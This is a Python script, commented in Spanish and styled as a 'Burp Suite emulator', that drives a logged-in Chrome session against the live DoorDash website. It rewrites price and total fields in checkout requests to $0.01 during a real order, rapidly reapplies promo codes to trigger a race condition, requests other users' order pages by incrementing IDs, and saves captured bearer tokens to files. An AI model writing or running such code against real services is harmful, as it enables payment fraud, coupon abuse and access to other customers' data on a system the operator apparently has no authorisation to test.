"""
🔥 BURP SUITE EMULATOR - Request Interceptor & Modifier
Interceptar y modificar requests para testing de vulnerabilidades
"""

from playwright.sync_api import sync_playwright, Route
import json
import time
from typing import Dict, List

class BurpEmulator:
    """Emular Burp Suite con Playwright"""
    
    def __init__(self):
        self.intercepted_requests = []
        self.vulnerabilities_found = []
    
    def connect_to_chrome(self):
        """Conectar al Chrome ya abierto"""
        print("🔗 Conectando al Chrome con sesión de DoorDash...")
        
        playwright = sync_playwright().start()
        browser = playwright.chromium.connect_over_cdp('http://localhost:9222')
        context = browser.contexts[0]
        page = context.pages[0]
        
        print(f"✅ Conectado - URL: {page.url}")
        
        return playwright, browser, context, page
    
    def test_race_condition_promo(self, page):
        """TEST 1: Race Condition en Códigos Promocionales"""
        print("\n" + "="*70)
        print("🏃 TEST 1: RACE CONDITION - Códigos Promocionales")
        print("="*70)
        
        print("\n[*] Configurando interceptor...")
        
        promo_applied_count = 0
        
        def intercept_promo_request(route: Route):
            """Interceptar requests de promo codes"""
            nonlocal promo_applied_count
            
            request = route.request
            
            # Detectar request de promo code
            if '/promo' in request.url.lower() or '/coupon' in request.url.lower():
                print(f"\n  🎯 Interceptado: {request.method} {request.url}")
                
                try:
                    post_data = request.post_data
                    if post_data:
                        print(f"     Data: {post_data[:200]}")
                except:
                    pass
                
                # Continuar con el request
                route.continue_()
                return
            
            route.continue_()
        
        # Activar interceptor
        page.route('**/*', intercept_promo_request)
        
        print("\n[*] Intentando aplicar código promocional múltiples veces...")
        print("    NOTA: Necesitas tener items en el carrito")
        
        # Intentar navegar a checkout
        try:
            page.goto('https://www.doordash.com/checkout/', timeout=10000)
            time.sleep(2)
            
            # Buscar campo de promo code
            promo_input = page.locator('input[placeholder*="promo" i], input[placeholder*="code" i], input[name*="promo" i]')
            
            if promo_input.count() > 0:
                print(f"  ✓ Campo de promo encontrado")
                
                # Probar código de prueba
                test_code = "WELCOME"
                
                print(f"\n  [*] Aplicando código: {test_code}")
                promo_input.first.fill(test_code)
                
                # Buscar botón de apply
                apply_btn = page.locator('button:has-text("Apply"), button:has-text("Add")')
                
                if apply_btn.count() > 0:
                    # Click múltiples veces rápidamente (race condition)
                    print(f"  [*] Clickeando Apply 10 veces rápidamente...")
                    
                    for i in range(10):
                        apply_btn.first.click()
                        time.sleep(0.05)  # 50ms entre clicks = race
                    
                    time.sleep(2)
                    
                    # Ver si funcionó
                    print("\n  [*] Verificando resultado...")
                    
                else:
                    print("  ✗ Botón Apply no encontrado")
            else:
                print("  ℹ️  Campo de promo no encontrado (puede que necesites items en carrito)")
        
        except Exception as e:
            print(f"  ⚠️  Error: {str(e)[:100]}")
        
        page.unroute('**/*')
    
    def test_price_manipulation(self, page):
        """TEST 2: Price Manipulation en Checkout"""
        print("\n" + "="*70)
        print("💰 TEST 2: PRICE MANIPULATION")
        print("="*70)
        
        print("\n[*] Configurando interceptor de APIs...")
        
        modified_count = 0
        
        def intercept_checkout_api(route: Route):
            """Interceptar y modificar requests de checkout"""
            nonlocal modified_count
            
            request = route.request
            url = request.url
            
            # Buscar APIs de checkout/cart/order
            suspicious_apis = ['/checkout', '/cart', '/order', '/payment', '/total']
            
            if any(api in url.lower() for api in suspicious_apis):
                print(f"\n  🎯 API Interceptada: {request.method} {url}")
                
                # Si es POST/PUT/PATCH con JSON
                if request.method in ['POST', 'PUT', 'PATCH']:
                    try:
                        post_data = request.post_data
                        
                        if post_data:
                            # Intentar parsear JSON
                            try:
                                data = json.loads(post_data)
                                print(f"     Original Data: {json.dumps(data, indent=2)[:300]}")
                                
                                # MODIFICAR: Intentar cambiar precios
                                modified = False
                                
                                if 'price' in str(data).lower():
                                    print("\n  🚨 INTENTANDO PRICE MANIPULATION...")
                                    
                                    # Buscar campos de precio y modificarlos
                                    def modify_prices(obj):
                                        if isinstance(obj, dict):
                                            for key in obj:
                                                if 'price' in key.lower() or 'total' in key.lower():
                                                    old_value = obj[key]
                                                    obj[key] = 0.01  # Cambiar a $0.01
                                                    print(f"     Modified {key}: {old_value} → 0.01")
                                                    return True
                                                elif isinstance(obj[key], (dict, list)):
                                                    if modify_prices(obj[key]):
                                                        return True
                                        elif isinstance(obj, list):
                                            for item in obj:
                                                if modify_prices(item):
                                                    return True
                                        return False
                                    
                                    modified = modify_prices(data)
                                    
                                    if modified:
                                        modified_count += 1
                                        print(f"\n  ✅ Request modificado #{modified_count}")
                                        print(f"     Nueva Data: {json.dumps(data, indent=2)[:300]}")
                                        
                                        # Enviar request modificado
                                        route.continue_(post_data=json.dumps(data))
                                        return
                            
                            except json.JSONDecodeError:
                                pass
                    
                    except Exception as e:
                        print(f"     Error modificando: {str(e)[:50]}")
            
            # Continuar sin modificar
            route.continue_()
        
        # Activar interceptor
        page.route('**/*', intercept_checkout_api)
        
        print("\n[*] Interceptor activo")
        print("    Navega manualmente al checkout en el Chrome")
        print("    Intenta hacer una orden")
        print("    Las requests serán interceptadas y modificadas automáticamente\n")
        print("⏳ Esperando 60 segundos para que navegues...")
        
        time.sleep(60)
        
        print(f"\n📊 Requests modificados: {modified_count}")
        
        if modified_count > 0:
            print("\n🚨 PRICE MANIPULATION INTENTADO!")
            print("   Verifica si la orden se procesó con precio modificado")
            self.vulnerabilities_found.append({
                'type': 'Price Manipulation',
                'severity': 'CRITICAL',
                'requests_modified': modified_count
            })
        
        page.unroute('**/*')
    
    def test_idor_orders(self, page):
        """TEST 3: IDOR en Orders"""
        print("\n" + "="*70)
        print("🔑 TEST 3: IDOR - Acceso a Órdenes de Otros Usuarios")
        print("="*70)
        
        print("\n[*] Buscando IDs de órdenes...")
        
        # Ir a orders
        try:
            page.goto('https://www.doordash.com/orders/', timeout=15000)
            time.sleep(3)
            
            # Extraer IDs de órdenes
            order_ids = page.evaluate('''() => {
                const links = Array.from(document.querySelectorAll('a[href*="/orders/"]'));
                return links
                    .map(link => link.href.match(/\\/orders\\/([^/?]+)/))
                    .filter(match => match)
                    .map(match => match[1]);
            }''')
            
            if order_ids and len(order_ids) > 0:
                print(f"  ✓ {len(order_ids)} órdenes encontradas")
                
                base_id = order_ids[0]
                print(f"  → ID base: {base_id}")
                
                # Intentar IDs modificados
                print("\n  [*] Intentando acceder a órdenes modificadas...")
                
                test_ids = []
                
                # Si es numérico, probar +/- 1,2,3
                if base_id.isdigit():
                    base_num = int(base_id)
                    test_ids = [
                        base_num - 3,
                        base_num - 2,
                        base_num - 1,
                        base_num + 1,
                        base_num + 2,
                        base_num + 3,
                    ]
                else:
                    # Si es alfanumérico, probar variaciones
                    test_ids = [base_id[:-1] + 'a', base_id[:-1] + 'b']
                
                for test_id in test_ids:
                    print(f"\n  [*] Testing: /orders/{test_id}")
                    
                    try:
                        response = page.goto(f'https://www.doordash.com/orders/{test_id}', 
                                           wait_until='load', timeout=5000)
                        
                        status = response.status
                        
                        if status == 200:
                            # Verificar si muestra datos
                            content = page.content()
                            
                            if 'order' in content.lower() and 'total' in content.lower():
                                print(f"    🚨 IDOR POSIBLE! Status 200 con contenido")
                                
                                self.vulnerabilities_found.append({
                                    'type': 'IDOR - Orders',
                                    'severity': 'HIGH',
                                    'order_id': str(test_id),
                                    'status': 200
                                })
                        elif status == 403:
                            print(f"    ✓ 403 Forbidden (protegido)")
                        elif status == 404:
                            print(f"    ✓ 404 Not Found (no existe)")
                        else:
                            print(f"    ? {status}")
                    
                    except Exception as e:
                        print(f"    ✗ Error: {str(e)[:50]}")
                    
                    time.sleep(0.5)
            else:
                print("  ℹ️  No hay órdenes en tu historial")
                print("     Necesitas hacer una orden primero para testear IDOR")
        
        except Exception as e:
            print(f"  ✗ Error: {str(e)[:100]}")
    
    def test_jwt_extraction(self, page):
        """TEST 4: Extraer JWT Token para testing avanzado"""
        print("\n" + "="*70)
        print("🔐 TEST 4: JWT TOKEN EXTRACTION")
        print("="*70)
        
        print("\n[*] Interceptando requests para extraer JWT...")
        
        jwt_tokens = []
        
        def capture_jwt(route: Route):
            """Capturar JWT tokens de headers"""
            request = route.request
            headers = request.headers
            
            # Buscar Authorization header
            if 'authorization' in headers:
                auth = headers['authorization']
                
                if 'bearer' in auth.lower():
                    token = auth.split(' ')[-1]
                    
                    if token not in jwt_tokens:
                        jwt_tokens.append(token)
                        print(f"\n  🎯 JWT Token found!")
                        print(f"     URL: {request.url[:60]}")
                        print(f"     Token: {token[:50]}...")
            
            route.continue_()
        
        page.route('**/*', capture_jwt)
        
        print("\n[*] Esperando requests con JWT...")
        print("    Navega en la página para generar requests")
        
        # Hacer scroll y navigation para generar requests
        page.evaluate('window.scrollTo(0, document.body.scrollHeight)')
        time.sleep(2)
        
        try:
            page.goto('https://www.doordash.com/orders/', timeout=10000)
            time.sleep(2)
        except:
            pass
        
        page.unroute('**/*')
        
        if jwt_tokens:
            print(f"\n✅ {len(jwt_tokens)} JWT token(s) extraídos!")
            
            for i, token in enumerate(jwt_tokens, 1):
                print(f"\n[{i}] {token}")
                
                # Guardar
                with open(f'jwt_token_{i}.txt', 'w') as f:
                    f.write(token)
                
                print(f"   💾 Guardado en: jwt_token_{i}.txt")
            
            return jwt_tokens
        else:
            print("\n⚠️  No se encontraron JWT tokens")
            print("   DoorDash podría usar solo cookies HTTP-only")
            return []
    
    def run_all_tests(self):
        """Ejecutar todos los tests"""
        print("\n🔥 BURP SUITE EMULATOR - INICIANDO")
        print("="*70)
        
        playwright, browser, context, page = self.connect_to_chrome()
        
        try:
            # Test 1: Extract JWT
            jwt_tokens = self.test_jwt_extraction(page)
            
            # Test 2: IDOR Orders
            self.test_idor_orders(page)
            
            # Test 3: Price Manipulation
            self.test_price_manipulation(page)
            
            # Test 4: Race Condition (si quieren)
            # self.test_race_condition_promo(page)
            
            # Resumen
            print("\n" + "="*70)
            print("📊 RESUMEN FINAL")
            print("="*70)
            
            if self.vulnerabilities_found:
                print(f"\n🎯 {len(self.vulnerabilities_found)} POSIBLES VULNERABILIDADES:")
                
                for i, vuln in enumerate(self.vulnerabilities_found, 1):
                    print(f"\n[{i}] {vuln['type']}")
                    print(f"    Severity: {vuln['severity']}")
                    for key, value in vuln.items():
                        if key not in ['type', 'severity']:
                            print(f"    {key}: {value}")
                
                # Guardar
                with open('vulnerabilities_found.json', 'w') as f:
                    json.dump(self.vulnerabilities_found, f, indent=2)
                
                print(f"\n💾 Guardado en: vulnerabilities_found.json")
                print("\n🚀 NEXT: Verificar manualmente y reportar si son válidos")
            
            else:
                print("\n✓ No se encontraron vulnerabilidades obvias")
                print("  Pero hemos aprendido sobre la implementación de DoorDash")
            
            if jwt_tokens:
                print(f"\n🔑 JWT Tokens extraídos: {len(jwt_tokens)}")
                print("   Estos pueden usarse para testing más avanzado")
            
            print("\n" + "="*70)
            print("✅ Testing completado")
            print("   Chrome sigue abierto para testing manual")
            
        except KeyboardInterrupt:
            print("\n\n⚠️  Interrumpido por usuario")
        except Exception as e:
            print(f"\n❌ Error: {e}")
        finally:
            print("\nPresiona CTRL+C en la otra terminal para cerrar Chrome")


def main():
    emulator = BurpEmulator()
    emulator.run_all_tests()


if __name__ == "__main__":
    main()
